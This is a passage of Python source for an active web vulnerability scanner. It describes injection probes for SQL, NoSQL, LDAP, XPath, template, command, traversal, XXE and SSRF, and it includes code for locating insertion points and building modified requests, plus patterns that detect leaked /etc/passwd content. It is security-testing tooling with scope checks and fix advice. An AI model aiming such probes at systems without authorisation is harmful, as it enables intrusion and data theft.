"""Active scanner (Burp "active scan"): sends attack payloads into every insertion
point of a request and reports confirmed behaviour as issues.

Insertion points: query parameters, body parameters (urlencoded, JSON - top level
and every scalar leaf of nested objects/arrays -, multipart), cookies, the Referer / User-Agent headers, any header names the user
picks, and the last path segment —
plus *nested* data inside parameter/cookie values (URL-encoded, base64, JSON,
':' or '|' separated parts, up to three layers deep), re-encoded around the payload.

Checks (each stops at the first confirmed finding for that insertion point):
  * SQL injection — error-based, boolean-based (two independent true/false pairs
    against a stable baseline, payload reflections removed before comparing, the hit
    repeated with fresh values so a page that changes by chance is not one),
    time-based (see below),
    out-of-band (Oracle/MSSQL/PostgreSQL/MySQL payloads) when an OAST session runs.
  * Reflected XSS — a canary finds the reflection, its context (HTML text, comment,
    raw text such as title/textarea/style, attribute with its quote, script string with its quote)
    decides the probe, and the probe must come back unencoded *in that same context*.
    A bare reflection in a URL attribute, an event handler or script code is
    reported as tentative.
  * Server-side template injection — ``A*B`` in several template syntaxes, the
    product must appear (and not be in the baseline).
  * NoSQL injection (MongoDB) — Mongo error signatures after ``' " \\ { $``, boolean JS
    (``' && '1'=='1`` vs ``'1'=='2``, reflection-clean like SQLi), operator injection
    (``{"$ne": x}`` / ``p[$ne]=x`` must succeed where the original failed, while a
    ``$eq`` control must not, twelve more controls that must fail show that the page does not change by
    itself nor by the operator's name, at most two operators that can match are sent), time-based ``sleep()`` (serial, noise-gated).
  * LDAP injection — filter syntax errors of LDAP libraries after ``(`` and ``\\``, boolean conditions in
    filter syntax. XPath injection — XPath library errors after a quote, boolean conditions with XPath
    functions that SQL cannot parse. A hit is repeated like SQLi. They run before the
    other checks, so that SQLi does not add its "quote parity" candidate to a point that is one of them.
  * Server-side prototype pollution (JSON bodies only) — ``json spaces`` indentation and the
    ``status`` of a deliberately broken JSON body, via ``__proto__`` and
    ``constructor.prototype``. Runs serially after the other checks and always sends a
    reset; the finding warns that the server's state was modified.
  * AngularJS client-side template injection — ``{{a*b}}`` reflected raw inside an ng-app
    page; tentative unless Chromium renders it and shows the product.
  * OS command injection — output (shell arithmetic, or the whole value run as a command), time
    (sleep / ping), OAST.
  * Path traversal / file read — classic, absolute, stripped, URL/double-encoded,
    null-byte and prefix-preserving variants; /etc/passwd or win.ini must appear (plain or
    HTML-encoded).
  * XXE (XML bodies) and XInclude (any parameter) — file read or OAST.
  * SSRF / external interaction — OAST URLs in URL-like parameters and headers.
  * Open redirect and CRLF / header injection.

Time-based checks run after everything else, one request at a time, so no other
scan traffic skews them. Five baseline samples measure the target's own jitter;
if it is too noisy the timing checks are skipped (and logged). A hit needs the
long delay, a fast 0-second control, and a shorter second delay that scales with it.

Only hosts in the scope captured when the scan started are contacted (fail-closed:
no scope, no scan; the Host header is checked too). The
attack request/response behind each finding is stored in History as ``scanner``
and linked from the issue.
"""
from __future__ import annotations

import asyncio
import base64
import binascii
import hashlib
import json
import statistics
import random
import os
import re
import socket
import string
import time
from collections import Counter
from dataclasses import dataclass, field, replace
from html.entities import codepoint2name
from itertools import islice
from typing import Any, Awaitable, Callable, Optional
from urllib.parse import parse_qsl, quote, unquote, urlsplit, urlunsplit

import httpx

from blackwall import agentpolicy, httpsend, passive
from blackwall.htmlread import XssCtx, contexts, loads_script, unescape

# -- issue catalog (merged into the shared Issues catalog) --------------------------
passive.CATALOG.update({
    "sqli": {"sev": "high", "name": ("SQL enjeksiyonu", "SQL injection"),
        "desc": ("Parametre SQL sorgusuna kaçışsız giriyor; veritabanı okunabilir veya değiştirilebilir.",
                 "The parameter reaches an SQL query unescaped; the database can be read or changed."),
        "fix": ("Parametreli sorgu (prepared statement) kullanın.", "Use parameterised queries (prepared statements).")},
    "xss": {"sev": "high", "name": ("Yansıyan XSS (doğrulandı)", "Cross-site scripting (reflected)"),
        "desc": ("Gönderilen HTML/JS karakterleri yanıtta kodlanmadan dönüyor; tarayıcıda script çalıştırılabilir.",
                 "Injected HTML/JS characters come back unencoded, so script can run in the victim's browser."),
        "fix": ("Çıktıyı bağlamına göre kodlayın ve CSP ekleyin.", "Encode output for its context and add a CSP.")},
    "ssti": {"sev": "high", "name": ("Sunucu taraflı şablon enjeksiyonu", "Server-side template injection"),
        "desc": ("Şablon ifadesi sunucuda değerlendiriliyor; çoğu motorda kod çalıştırmaya varır.",
                 "A template expression is evaluated on the server; in most engines this leads to code execution."),
        "fix": ("Kullanıcı girdisini şablon olarak işlemeyin, yalnız veri olarak geçin.", "Never render user input as a template; pass it as data.")},
    "nosqli": {"sev": "high", "name": ("NoSQL enjeksiyonu", "NoSQL injection"),
        "desc": ("Parametre bir NoSQL (MongoDB) sorgusunu değiştirebiliyor: operatör ($ne, $regex) ya da JavaScript ($where) enjeksiyonu; kimlik doğrulama atlatma ve veri okuma mümkün.",
                 "The parameter can change a NoSQL (MongoDB) query: operator ($ne, $regex) or JavaScript ($where) injection; authentication bypass and data theft are possible."),
        "fix": ("Girdiyi sorguya nesne olarak geçirmeyin; tip doğrulayın (string), operatör anahtarlarını ($...) reddedin, $where/JS kullanmayın.",
                "Never pass raw input into a query object; enforce types (string), reject operator keys ($...) and avoid $where / server-side JS.")},
    "ldapi": {"sev": "high", "name": ("LDAP enjeksiyonu", "LDAP injection"),
        "desc": ("Parametre bir LDAP arama filtresine kaçışsız giriyor; filtre değiştirilebilir: dizindeki kayıtlar okunabilir, filtreyle yapılan giriş atlatılabilir.",
                 "The parameter reaches an LDAP search filter unescaped; the filter can be changed: directory entries can be read and a login that relies on the filter bypassed."),
        "fix": ("Değeri filtreye koymadan önce RFC 4515'e göre kaçışlayın (\\ * ( ) ve NUL → \\5c \\2a \\28 \\29 \\00; ör. ldap_escape, escape_filter_chars) ve girdiyi izin listesiyle doğrulayın.",
                "Escape the value for the filter (RFC 4515: \\ * ( ) and NUL → \\5c \\2a \\28 \\29 \\00; e.g. ldap_escape, escape_filter_chars) and validate input against an allow-list.")},
    "xpathi": {"sev": "high", "name": ("XPath enjeksiyonu", "XPath injection"),
        "desc": ("Parametre bir XPath ifadesine kaçışsız giriyor; ifade değiştirilebilir: XML belgesinin tamamı okunabilir, ifadeyle yapılan giriş atlatılabilir.",
                 "The parameter reaches an XPath expression unescaped; the expression can be changed: the whole XML document can be read and a login that relies on it bypassed."),
        "fix": ("Değeri ifadeye birleştirmeyin; XPath değişkeni olarak bağlayın ($ad) ya da girdiyi izin listesiyle doğrulayın.",
                "Do not concatenate the value into the expression; bind it as an XPath variable ($name) or validate input against an allow-list.")},
    "sspp": {"sev": "high", "name": ("Sunucu taraflı prototype pollution", "Server-side prototype pollution"),
        "desc": ("JSON gövdesindeki __proto__ / constructor.prototype anahtarları sunucu sürecinin Object.prototype nesnesini değiştirdi. DİKKAT: tarama sunucu durumunu değiştirdi (geri alma denendi; kalıcıysa uygulamayı yeniden başlatın).",
                 "__proto__ / constructor.prototype keys in a JSON body changed Object.prototype in the server process. WARNING: the scan modified server state (a reset was attempted; restart the application if the change persists)."),
        "fix": ("Birleştirme/klonlama kodunda __proto__, constructor ve prototype anahtarlarını reddedin; Object.create(null) ya da Map kullanın; güncel kütüphane sürümleri.",
                "Reject __proto__, constructor and prototype keys in merge/clone code; use Object.create(null) or Map; update the libraries.")},
    "csti": {"sev": "medium", "name": ("AngularJS istemci taraflı şablon enjeksiyonu", "AngularJS client-side template injection"),
        "desc": ("Yansıyan değer bir AngularJS (ng-app) bölgesinde ham {{ }} ifadesi olarak dönüyor; AngularJS ifadeyi değerlendirir ve sandbox kaçışıyla XSS'e varılır.",
                 "The reflected value comes back as a raw {{ }} expression inside an AngularJS (ng-app) region; AngularJS evaluates it and a sandbox escape leads to XSS."),
        "fix": ("Kullanıcı girdisini ng-app bölgesine koymayın ya da ng-non-bindable ile işaretleyin; sunucuda {{ ve }} kaçışlayın; AngularJS'i güncelleyin/kaldırın.",
                "Keep user input out of ng-app regions or mark it ng-non-bindable; escape {{ and }} on the server; upgrade or drop AngularJS.")},
    "cmdi": {"sev": "high", "name": ("İşletim sistemi komut enjeksiyonu", "OS command injection"),
        "desc": ("Parametre bir kabuk komutuna giriyor; sunucuda komut çalıştırılabilir.",
                 "The parameter reaches a shell command; arbitrary commands can run on the server."),
        "fix": ("Kabuk çağırmayın; argümanları ayrı geçin ve girdiyi izin listesiyle doğrulayın.",
                "Avoid the shell; pass arguments separately and validate input against an allow-list.")},
    "path-traversal": {"sev": "high", "name": ("Path traversal / dosya okuma", "Path traversal"),
        "desc": ("Parametreyle sunucudaki rastgele dosyalar okunabiliyor.", "Arbitrary files on the server can be read through the parameter."),
        "fix": ("Dosya adını izin listesiyle eşleyin, yolu kanonikleştirip temel dizin içinde olduğunu doğrulayın.",
                "Map file names via an allow-list; canonicalise the path and verify it stays in the base directory.")},
    "xxe": {"sev": "high", "name": ("XML dış varlık (XXE) enjeksiyonu", "XML external entity injection"),
        "desc": ("XML ayrıştırıcı dış varlıkları çözüyor; dosya okuma ve SSRF mümkün.",
                 "The XML parser resolves external entities: file read and SSRF are possible."),
        "fix": ("Ayrıştırıcıda DTD ve dış varlıkları kapatın.", "Disable DTDs and external entities in the parser.")},
    "xinclude": {"sev": "high", "name": ("XInclude enjeksiyonu", "XInclude injection"),
        "desc": ("Parametre sunucu tarafında bir XML belgesine giriyor ve XInclude işleniyor.",
                 "The parameter is placed into a server-side XML document and XInclude is processed."),
        "fix": ("XInclude işlemeyi kapatın, girdiyi XML'e eklemeden önce kodlayın.", "Disable XInclude and encode input before embedding it in XML.")},
    "ssrf": {"sev": "high", "name": ("SSRF / dış servis etkileşimi", "SSRF / external service interaction"),
        "desc": ("Sunucu, enjekte edilen alan adına DNS/HTTP isteği yaptı (OAST).",
                 "The server made a DNS/HTTP request to the injected domain (OAST)."),
        "fix": ("Sunucu taraflı istek hedeflerini izin listesine göre doğrulayın, iç ağa erişimi engelleyin.",
                "Validate server-side request targets against an allow-list and block internal destinations.")},
    "xss-blind": {"sev": "high", "name": ("Kör / kayıtlı XSS (OAST)", "Blind / stored cross-site scripting (OAST)"),
        "desc": ("Enjekte edilen HTML daha sonra bir tarayıcıda (ör. yönetici paneli) çalıştı ve OAST alan adından kaynak yükledi.",
                 "Injected HTML later ran in a browser (e.g. an admin view) and loaded a resource from the OAST domain."),
        "fix": ("Girdiyi saklarken değil gösterirken bağlamına göre kodlayın; CSP ekleyin.",
                "Encode the value for its context wherever it is displayed; add a CSP.")},
    "oob-interaction": {"sev": "high", "name": ("Bant dışı etkileşim (OAST)", "Out-of-band interaction (OAST)"),
        "desc": ("Enjekte edilen payload sunucunun dış bir alan adına bağlanmasına yol açtı; kör enjeksiyon kanıtı.",
                 "An injected payload made the server contact an external domain: evidence of blind injection."),
        "fix": ("Ayrıntıda belirtilen kontrol türüne göre düzeltin.", "Fix according to the check named in the detail.")},
    "open-redirect-active": {"sev": "medium", "name": ("Açık yönlendirme (doğrulandı)", "Open redirection (confirmed)"),
        "desc": ("Parametre, yanıtı dış bir alan adına yönlendiriyor.", "The parameter redirects the response to an external domain."),
        "fix": ("Yönlendirme hedefini izin listesine göre doğrulayın.", "Validate redirect targets against an allow-list.")},
    "crlf": {"sev": "medium", "name": ("CRLF / header enjeksiyonu", "HTTP response header injection"),
        "desc": ("Parametredeki CRLF yanıta yeni header ekliyor (response splitting, cookie set).",
                 "CRLF in the parameter adds new response headers (response splitting, setting cookies)."),
        "fix": ("Header değerlerinden CR/LF karakterlerini temizleyin.", "Strip CR/LF from header values.")},
})

CHECKS = ("sqli", "xss", "bxss", "ssti", "nosqli", "ldapi", "xpathi", "sspp", "csti", "cmdi", "traversal", "xxe", "ssrf",
          "redirect", "crlf")
IP_KINDS = ("query", "body", "cookie", "header", "path", "nested")
URLISH_NAMES = re.compile(r"(?i)(url|uri|link|href|src|dest|redirect|redir|next|return|goto|target|feed|host|"
                          r"site|domain|callback|webhook|image|img|path|file|stockapi|api)")
FILEISH_NAMES = re.compile(r"(?i)(file|filename|path|doc|document|page|template|include|img|image|name|folder|dir|load)")
# Header names the user may add as insertion points: an RFC 7230 token, and not one
# that frames or routes the request (or has an insertion-point kind of its own).
_HEADER_TOKEN = re.compile(r"[!#$%&'*+.^_`|~0-9A-Za-z-]{1,100}")
FORBIDDEN_HEADERS = frozenset({"host", "content-length", "transfer-encoding", "cookie", "connection",
                               "keep-alive", "proxy-connection", "te", "trailer", "upgrade", "expect"})
PASSWD = re.compile(r"root:[^:\n]*:0:0:")
WININI = re.compile(r"(?i)\[fonts\]|; for 16-bit app support")


def _file_hit(text: str, *patterns: re.Pattern) -> Optional[tuple[str, str]]:
    """(text, match) of a known file's content, also when the page shows it HTML-encoded (root&#x3a;x&#x3a;0)."""
    for t in (text, unescape(text)) if "&" in text else (text,):
        for p in patterns:
            m = p.search(t)
            if m:
                return t, m.group(0)
    return None


def _rand(n: int = 8) -> str:
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


# -- request model + insertion points -------------------------------------------------
@dataclass
class Base:
    method: str
    url: str
    headers: list[tuple[str, str]]
    body: bytes

    @property
    def ctype(self) -> str:
        return next((v.lower() for k, v in self.headers if k.lower() == "content-type"), "")


@dataclass
class InsertionPoint:
    kind: str           # query | body | json | multipart | cookie | header | path | xml
    name: str
    value: str
    index: int = 0      # position among same-kind points
    # Nested data inside the value (outermost first): ("url",), ("b64", urlsafe, padded),
    # ("json", key), ("split", sep, i). `value` is then the innermost piece and
    # `outer` the whole value of the parameter/cookie it lives in.
    layers: tuple = ()
    outer: str = ""
    # JSON body leaf below the top level: keys / list indexes from the root (``name`` is
    # then the readable path, e.g. ``user.name`` or ``items[0].id``). Empty for top-level keys.
    path: tuple = ()

    @property
    def label(self) -> str:
        out = f"{self.kind}:{self.name}"
        if self.layers:
            out += f" [{' → '.join(_layer_label(l) for l in self.layers)}]"
        # a byte of a name that is no UTF-8 is shown as \udcXX: neither SQLite nor a JSON answer holds it as it is
        return out.encode("utf-8", "backslashreplace").decode()


# -- nested data (Burp: "scan nested insertion points") ---------------------------------
NESTED_MAX_DEPTH = 3
NESTED_MAX_POINTS = 12          # per parameter
JSON_MAX_POINTS = 50            # JSON body leaves below the top level, per request
JSON_MAX_DEPTH = 8
_B64 = re.compile(r"^[A-Za-z0-9+/_-]{8,}={0,2}$")


def _layer_label(layer: tuple) -> str:
    if layer[0] == "split":
        return f"split {layer[1]!r} #{layer[2]}"
    if layer[0] == "json":
        return f"json {layer[1]}"
    return layer[0]


def _b64_decode(v: str) -> Optional[tuple[str, bool, bool]]:
    """Decoded text if ``v`` looks like base64 of readable text: (text, urlsafe, padded)."""
    if not _B64.fullmatch(v) or v.isdigit() or v.isalpha():
        return None
    urlsafe = "-" in v or "_" in v
    try:
        raw = (base64.urlsafe_b64decode if urlsafe else base64.b64decode)(v + "=" * (-len(v) % 4))
        text = raw.decode("utf-8")
    except (binascii.Error, ValueError, UnicodeDecodeError):
        return None
    if not text or any(ord(ch) < 0x20 and ch not in "\t\r\n" for ch in text):
        return None
    return text, urlsafe, v.endswith("=")


def _json_text(v: Any) -> str:
    """A JSON scalar as the text of an insertion point."""
    return json.dumps(v) if v is None or isinstance(v, bool) else str(v)


def _nested(value: str, layers: tuple, depth: int, out: list[tuple[tuple, str]]) -> None:
    """Collect (layers, piece) for every piece of nested data inside ``value``."""
    if depth >= NESTED_MAX_DEPTH or len(value) > 4000 or len(out) >= NESTED_MAX_POINTS:
        return
    if re.search(r"%[0-9A-Fa-f]{2}", value):
        dec = unquote(value)
        if dec != value:
            _nested(dec, layers + (("url",),), depth + 1, out)
            return
    s = value.strip()
    if s.startswith("{"):
        try:
            obj = json.loads(s)
        except ValueError:
            obj = None
        if isinstance(obj, dict):
            for k, v in obj.items():
                if not isinstance(v, (dict, list)):
                    out.append((layers + (("json", k),), _json_text(v)))
                    if isinstance(v, str):
                        _nested(v, layers + (("json", k),), depth + 1, out)
            return
    b = _b64_decode(value)
    if b:
        text, urlsafe, padded = b
        lay = layers + (("b64", urlsafe, padded),)
        out.append((lay, text))
        _nested(text, lay, depth + 1, out)
        return
    if "://" not in value:
        for sep in (":", "|"):
            parts = value.split(sep)
            if 1 < len(parts) <= 8 and all(parts):
                for i, part in enumerate(parts):
                    out.append((layers + (("split", sep, i),), part))
                    _nested(part, layers + (("split", sep, i),), depth + 1, out)
                return


def _wrap(outer: str, layers: tuple, payload: str) -> str:
    """Put ``payload`` at the innermost layer of ``outer`` and re-encode outwards."""
    if not layers:
        return payload
    step, rest = layers[0], layers[1:]
    if step[0] == "url":
        return _enc(_wrap(unquote(outer), rest, payload))
    if step[0] == "b64":
        _, urlsafe, padded = step
        text = _b64_decode(outer)[0]
        enc = (base64.urlsafe_b64encode if urlsafe else base64.b64encode)(
            _wrap(text, rest, payload).encode("utf-8")).decode("ascii")
        return enc if padded else enc.rstrip("=")
    if step[0] == "json":
        obj = json.loads(outer)
        compact = ", " not in outer and ": " not in outer
        obj[step[1]] = _wrap(str(obj[step[1]]), rest, payload)
        return json.dumps(obj, separators=(",", ":") if compact else (", ", ": "))
    if step[0] == "split":
        parts = outer.split(step[1])
        parts[step[2]] = _wrap(parts[step[2]], rest, payload)
        return step[1].join(parts)
    raise ValueError(f"unknown layer {step!r}")


def nested_points(ip: "InsertionPoint") -> list["InsertionPoint"]:
    found: list[tuple[tuple, str]] = []
    _nested(ip.value, (), 0, found)
    return [InsertionPoint(ip.kind, ip.name, piece, ip.index, layers=lay, outer=ip.value, path=ip.path)
            for lay, piece in found[:NESTED_MAX_POINTS]]


def _json_path_name(path: tuple) -> str:
    out = ""
    for step in path:
        out += f"[{step}]" if isinstance(step, int) else (f".{step}" if out else str(step))
    return out


def _json_leaves(node: Any, path: tuple, depth: int, out: list[tuple[tuple, Any]]) -> None:
    """(path, value) for every scalar leaf below the top level of a JSON document."""
    if len(out) >= JSON_MAX_POINTS or depth > JSON_MAX_DEPTH:
        return
    items = node.items() if isinstance(node, dict) else enumerate(node) if isinstance(node, list) else ()
    for k, v in items:
        if len(out) >= JSON_MAX_POINTS:
            return
        if isinstance(v, (dict, list)):
            _json_leaves(v, path + (k,), depth + 1, out)
        elif path:                          # top-level scalars are the classic points
            out.append((path + (k,), v))


def _json_nested_total(body: bytes) -> int:
    """How many scalar values stand below the top level of a JSON body: what ``_json_leaves`` would give without its
    limits."""
    try:
        doc = json.loads(body)
    except (ValueError, RecursionError):
        return 0
    n, todo = 0, [doc] if isinstance(doc, list) else list(doc.values()) if isinstance(doc, dict) else []
    todo = [v for v in todo if isinstance(v, (dict, list))]
    while todo:
        node = todo.pop()
        for v in node.values() if isinstance(node, dict) else node:
            if isinstance(v, (dict, list)):
                todo.append(v)
            else:
                n += 1
    return n


def _json_set(obj: Any, path: tuple, value: Any) -> None:
    for step in path[:-1]:
        obj = obj[step]
    obj[path[-1]] = value


def _replace_part(src: str, index: int, make: Callable[[str], str]) -> Optional[str]:
    """``src`` (``a=1&b=2``) with its ``index``-th parameter replaced by ``make(part)``.
    Empty parts (``a=1&&b=2``) are kept but not counted, as ``parse_qsl`` skips them."""
    parts = src.split("&")
    n = -1
    for i, p in enumerate(parts):
        if p == "":
            continue
        n += 1
        if n == index:
            parts[i] = make(p)
            return "&".join(parts)
    return None


def _enc(s: str) -> str:
    return quote(s, safe="", errors="surrogateescape")     # a byte that is no UTF-8 goes back as it came


def _multipart_parts(body: bytes) -> list[tuple[str, bool, int, int]]:
    """(field name, is a file, start, end) of each named part of a multipart body; ``body[start:end]`` is its value.
    The delimiter is the first line that starts with ``--``. Works on bytes: file parts hold any."""
    first = re.search(rb"(?m)^--[^\r\n]*[^\r\n \t]", body)
    if not first:
        return []
    marks = list(re.finditer(rb"(?:\A|\r?\n)" + re.escape(first.group(0)) + rb"(?:--)?[ \t]*(?=\r?\n|\Z)", body))
    out = []
    for i, m in enumerate(marks):
        end = marks[i + 1].start() if i + 1 < len(marks) else len(body)
        head = re.compile(rb"\r?\n((?:[^\r\n]+\r?\n)+)\r?\n").match(body, m.end(), end)
        lines = re.sub(rb"\r?\n[ \t]+", b" ", head.group(1)) if head else b""       # a folded header is one line
        disp = re.search(rb"(?im)^content-disposition:([^\r\n]*)", lines)
        name = re.search(rb'(?i)[;\s]name=(?:"([^"]+)"|([^\s;"]+))', disp.group(1)) if disp else None
        if name:
            is_file = re.search(rb"(?i)[;\s]filename\*?=", disp.group(1)) is not None
            out.append(((name.group(1) or name.group(2)).decode("utf-8", "replace"), is_file, head.end(), end))
    return out


# An XML body whatever its Content-Type says; a form body never starts with a raw "<"
_XML_BODY = re.compile(rb"(?:\xef\xbb\xbf)?\s*<[?!A-Za-z_]")


def _json_body(ctype: str, body: bytes) -> bool:
    """A JSON body: its type says so, or it reads as a JSON object / list under another type. ``fetch()`` with a string
    sends text/plain and ``curl -d`` a form type. Never a multipart or XML type."""
    if "json" in ctype:
        return True
    if "multipart/" in ctype or "xml" in ctype or body.removeprefix(b"\xef\xbb\xbf").lstrip()[:1] not in (b"{", b"["):
        return False
    try:
        return isinstance(json.loads(body), (dict, list))
    except (ValueError, RecursionError):
        return False


def normalize_header_names(names: list[str]) -> list[str]:
    """Validated, de-duplicated header names; ValueError names the first bad one."""
    out: list[str] = []
    for n in names or []:
        n = (n or "").strip()
        if not n:
            continue
        if not _HEADER_TOKEN.fullmatch(n) or n.lower() in FORBIDDEN_HEADERS:
            raise ValueError(n[:60])
        if n.lower() not in {x.lower() for x in out}:
            out.append(n)
    return out[:20]


def insertion_points(base: Base, kinds: tuple[str, ...] = IP_KINDS,
                     header_names: tuple[str, ...] | list[str] = ()) -> list[InsertionPoint]:
    out: list[InsertionPoint] = []
    sp = urlsplit(base.url)
    if "query" in kinds:
        for i, (k, v) in enumerate(parse_qsl(sp.query, keep_blank_values=True, errors="surrogateescape")):
            out.append(InsertionPoint("query", k, v, i))
    if "body" in kinds and base.body:
        ct = base.ctype
        if _json_body(ct, base.body):
            try:
                obj = json.loads(base.body)
                if isinstance(obj, dict):
                    for k, v in obj.items():
                        if not isinstance(v, (dict, list)):
                            out.append(InsertionPoint("json", k, _json_text(v)))
                leaves: list[tuple[tuple, Any]] = []
                if isinstance(obj, list):
                    _json_leaves({0: obj}, (), 0, leaves)        # root array: paths start at [i]
                    leaves = [(p[1:], v) for p, v in leaves]
                else:
                    _json_leaves(obj, (), 0, leaves)
                for p, v in leaves:
                    text = v if isinstance(v, str) else json.dumps(v)
                    out.append(InsertionPoint("json", _json_path_name(p), text, path=p))
            except (ValueError, RecursionError):
                pass
        elif "multipart/form-data" in ct:
            for i, (name, is_file, start, end) in enumerate(_multipart_parts(base.body)):
                if not is_file:
                    out.append(InsertionPoint("multipart", name, base.body[start:end].decode("utf-8", "surrogateescape"), i))
        elif "xml" in ct or _XML_BODY.match(base.body):
            out.append(InsertionPoint("xml", "(body)", ""))
        else:
            try:
                for i, (k, v) in enumerate(parse_qsl(base.body.decode("utf-8"), keep_blank_values=True,
                                                     errors="surrogateescape")):
                    out.append(InsertionPoint("body", k, v, i))
            except UnicodeDecodeError:
                pass
    if "cookie" in kinds:
        # one count over every Cookie header: HTTP/2 clients may send one per cookie
        cookies = [part for k, v in base.headers if k.lower() == "cookie" for part in v.split(";")]
        for i, part in enumerate(cookies):
            n, sep, val = part.strip().partition("=")
            if sep and n:
                out.append(InsertionPoint("cookie", n, val, i))
    if "header" in kinds:
        present = {k.lower(): v for k, v in base.headers}
        out.append(InsertionPoint("header", "Referer", present.get("referer", f"{sp.scheme}://{sp.netloc}/")))
        out.append(InsertionPoint("header", "User-Agent", present.get("user-agent", "Mozilla/5.0")))
    if header_names:
        present = {k.lower(): v for k, v in base.headers}
        have = {ip.name.lower() for ip in out if ip.kind == "header"}
        for n in header_names:
            if n.lower() not in have:
                have.add(n.lower())
                out.append(InsertionPoint("header", n, present.get(n.lower(), "")))
    if "path" in kinds:
        seg = sp.path.rsplit("/", 1)[-1]
        if seg:
            out.append(InsertionPoint("path", "(last segment)", unquote(seg, errors="surrogateescape")))
    if "nested" in kinds:
        out += [n for ip in list(out) if ip.kind in ("query", "body", "json", "cookie", "multipart")
                for n in nested_points(ip)]
    return out


def build(base: Base, ip: InsertionPoint, value: str, raw: bool = False) -> tuple[str, list, bytes]:
    """Request with ``ip`` set to ``value`` (URL-encoded unless ``raw``)."""
    if ip.layers:
        # Nested point: rebuild the whole parameter value around the payload.
        value = _wrap(ip.outer, ip.layers, value)
        ip = InsertionPoint(ip.kind, ip.name, ip.outer, ip.index, path=ip.path)
    url, headers, body = base.url, list(base.headers), base.body
    if ip.kind in ("query", "body"):
        src = urlsplit(url).query if ip.kind == "query" else body.decode("utf-8", "replace")
        new = _replace_part(src, ip.index, lambda p: f"{p.split('=', 1)[0]}={value if raw else _enc(value)}")
        if new is None:
            new = src
        if ip.kind == "query":
            sp = urlsplit(url)
            url = urlunsplit((sp.scheme, sp.netloc, sp.path, new, sp.fragment))
        else:
            body = new.encode("utf-8")
    elif ip.kind == "json":
        obj = json.loads(body)
        if ip.path:
            _json_set(obj, ip.path, value)
        else:
            obj[ip.name] = value
        body = json.dumps(obj).encode("utf-8")
    elif ip.kind == "multipart":
        _name, _file, start, end = _multipart_parts(body)[ip.index]
        body = body[:start] + value.encode("utf-8", "surrogateescape") + body[end:]
    elif ip.kind == "cookie":
        new, n = [], -1
        for k, v in headers:
            if k.lower() == "cookie":
                parts = [p.strip() for p in v.split(";")]
                for i in range(len(parts)):
                    n += 1
                    if n == ip.index:
                        # Cookies are not URL-decoded by servers: send the payload as is,
                        # only ';' (cookie separator) and line breaks are neutralised.
                        safe = value.replace(";", "%3B").replace("\r", "").replace("\n", "")
                        parts[i] = f"{ip.name}={value if raw else safe}"
                v = "; ".join(parts)
            new.append((k, v))
        # the cookie jar / a macro re-login must not put the real value back
        new.append(("X-Blackwall-Keep-Cookie", ip.name))
        headers = new
    elif ip.kind == "header":
        headers = [(k, v) for k, v in headers if k.lower() != ip.name.lower()] + [(ip.name, value.replace("\r", "").replace("\n", ""))]
    elif ip.kind == "path":
        sp = urlsplit(url)
        head = sp.path.rsplit("/", 1)[0]
        url = urlunsplit((sp.scheme, sp.netloc, head + "/" + (value if raw else _enc(value)), sp.query, sp.fragment))
    elif ip.kind == "xml":
        body = value.encode("utf-8")
    return url, headers, body


# -- responses ---------------------------------------------------------------------------
CANCELLED = "cancelled"            # Resp.error of a request that was not sent: the scan was cancelled


MAX_TEXT = 400_000        # characters of an answer the checks look at


@dataclass
class Resp:
    status: Optional[int]
    text: str
    headers: list[tuple[str, str]]
    elapsed: float
    error: Optional[str] = None
    req: Optional[httpx.Request] = None
    raw: Optional[httpx.Response] = field(default=None, repr=False)
    hist_id: Optional[int] = None      # History id when the sender already stored this exchange
    shown: Optional[str] = None        # ``text`` as a hunt may read it, when that is less (agentpolicy.accounts.View)

    def header(self, name: str) -> str:
        n = name.lower()
        return next((v for k, v in self.headers if k.lower() == n), "")


def _echo_forms(c: str, raw_first: str = "") -> str:
    """Regex for one character as a page may echo it: raw, as an HTML reference (``&#39;``, ``&#039;``, ``&#x27;``,
    ``&quot;``), URL-encoded or escaped for a JSON / JS string. Encoded forms first (``&`` also starts ``&amp;``),
    except for the characters in ``raw_first``. Atomic: the first form that fits is final, so a match never backtracks."""
    if c.isascii() and c.isalnum():
        return c
    n = ord(c)
    name = "apos" if c == "'" else codepoint2name.get(n)
    forms = [rf"&#0*{n};", rf"&#[xX]0*(?i:{n:x});"] + ([f"&{name};"] if name else [])
    forms.append("(?i:" + "".join(f"%{b:02x}" for b in c.encode("utf-8", "surrogatepass")) + ")")
    forms.append("(?i:" + re.escape(f"\\u{n:04x}" if n < 0x10000 else json.dumps(c)[1:-1]) + ")")
    if c in "\n\r\t":
        forms.append(re.escape({"\n": "\\n", "\r": "\\r", "\t": "\\t"}[c]))
    elif c in "\"'/\\`":
        forms.append(re.escape("\\" + c))
    elif c == " ":
        forms.append(r"\+")
    forms.insert(0 if c in raw_first else len(forms), re.escape(c))
    return "(?>" + "|".join(forms) + ")"


def _echo_regex(payload: str) -> str:
    """Regex for ``payload`` as a page may echo it. ``&``, ``%`` and a backslash also start their own encoded form, so
    which one the page wrote is not known from the character alone: each way is tried for the whole payload (at most
    8 patterns). A choice per character would take exponential time on a run of backslashes."""
    ways = [""]
    for c in "&%\\":
        if c in payload:
            ways += [w + c for w in ways]
    return "|".join("".join(_echo_forms(c, w) for c in payload) for w in ways)


_ALNUM_RUN = re.compile(r"[0-9A-Za-z]+")


def strip_reflections(text: str, payloads: tuple[str, ...] | list[str]) -> str:
    """``text`` without the payloads as the page may echo them (raw, HTML-, URL- or JSON-encoded). The regex takes
    len(text) * len(payload) steps on a page that repeats the payload's start, so it is left out where the answer is
    known without it: letters and digits are echoed as they are, and every encoded form starts with & % \\ or +."""
    for p in payloads:
        if not p or max(_ALNUM_RUN.findall(p), key=len, default="") not in text:
            continue
        if any(c in text for c in "&%\\") or ("+" in text and " " in p):
            text = re.sub(_echo_regex(p), "", text)
        else:
            text = text.replace(p, "")
    return text


def _longest_common(a: str, b: str) -> tuple[int, int, int]:
    """(start in a, start in b, length) of the longest common substring, the earliest in ``a``, then in ``b``: what
    difflib's ``find_longest_match`` gives, in linear time on any text (a suffix automaton of ``b``)."""
    nxt: list[dict] = [{}]
    link, length, first = [-1], [0], [-1]      # first: where the state's strings first end in b
    last = 0
    for i, ch in enumerate(b):
        cur = len(nxt)
        nxt.append({})
        link.append(0)
        length.append(length[last] + 1)
        first.append(i)
        p = last
        while p != -1 and ch not in nxt[p]:
            nxt[p][ch] = cur
            p = link[p]
        if p != -1:
            q = nxt[p][ch]
            if length[q] != length[p] + 1:     # split q: only its short strings end here too
                clone = len(nxt)
                nxt.append(dict(nxt[q]))
                link.append(link[q])
                length.append(length[p] + 1)
                first.append(first[q])
